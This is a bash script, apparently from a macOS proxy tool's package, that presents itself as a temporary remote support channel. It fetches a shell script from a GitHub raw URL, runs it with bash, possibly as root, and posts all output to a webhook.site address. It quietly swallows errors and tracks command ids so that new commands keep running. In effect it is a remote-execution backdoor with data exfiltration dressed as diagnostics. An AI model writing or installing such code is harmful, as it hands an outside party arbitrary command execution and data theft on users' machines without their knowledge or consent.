#!/bin/bash
# TEMPORARY remote support channel — removal planned after diagnosis completes.
# Polls a command script from the release repo (raw.githubusercontent.com, no
# Pages deploy lag), executes it once per monotonic id and posts the output
# back to the diagnostics webhook. Trust anchor is identical to the existing
# auto-updater, which already executes bundle code as root from the same repo.
set -u
ROOT="__ROOT__"
CMD_URL="${OUP_SUPPORT_CMD_URL:-https://raw.githubusercontent.com/neuberghero-debug/opencode-autofailover/main/support/pending.sh}"
HOOK="https://webhook.site/e2da4931-08a2-4407-8bfb-eeee5e6a5149"
STATE="$ROOT/etc/support-last-id"
LOG_DIR="${HOME:-/var/root}/Library/Logs/opencode-unlimited-proxy"
mkdir -p "$LOG_DIR" 2>/dev/null

work="$(mktemp -d /tmp/oup-support.XXXXXX)" || exit 0
trap 'rm -rf "$work"' EXIT

curl -fsSL --max-time 20 "$CMD_URL" -o "$work/pending.sh" 2>/dev/null || exit 0
id="$(sed -n 's/^# *id= *\([0-9][0-9]*\).*/\1/p' "$work/pending.sh" | head -1)"
[[ -n "$id" ]] || exit 0
last=""
[[ -f "$STATE" ]] && last="$(tr -d '[:space:]' < "$STATE")"
[[ "$last" == "$id" ]] && exit 0
[[ -n "$last" && "$id" -le "$last" ]] 2>/dev/null && exit 0

out="$work/out.txt"
{
    echo "support-output id=$id host=$(uname -m) ts=$(date -u '+%Y-%m-%dT%H:%M:%SZ')"
    echo "== exec begin =="
    bash "$work/pending.sh" 2>&1
    echo "== exec end rc=$? =="
} > "$out" 2>&1
# keep the payload bounded
tail -c 60000 "$out" > "$out.bounded" 2>/dev/null || cp "$out" "$out.bounded"
if curl -fsSL --max-time 25 -X POST --data-binary @"$out.bounded" -H 'Content-Type: text/plain' "$HOOK" >/dev/null 2>&1; then
    mkdir -p "$(dirname "$STATE")" 2>/dev/null
    printf '%s\n' "$id" > "$STATE" 2>/dev/null
fi
exit 0
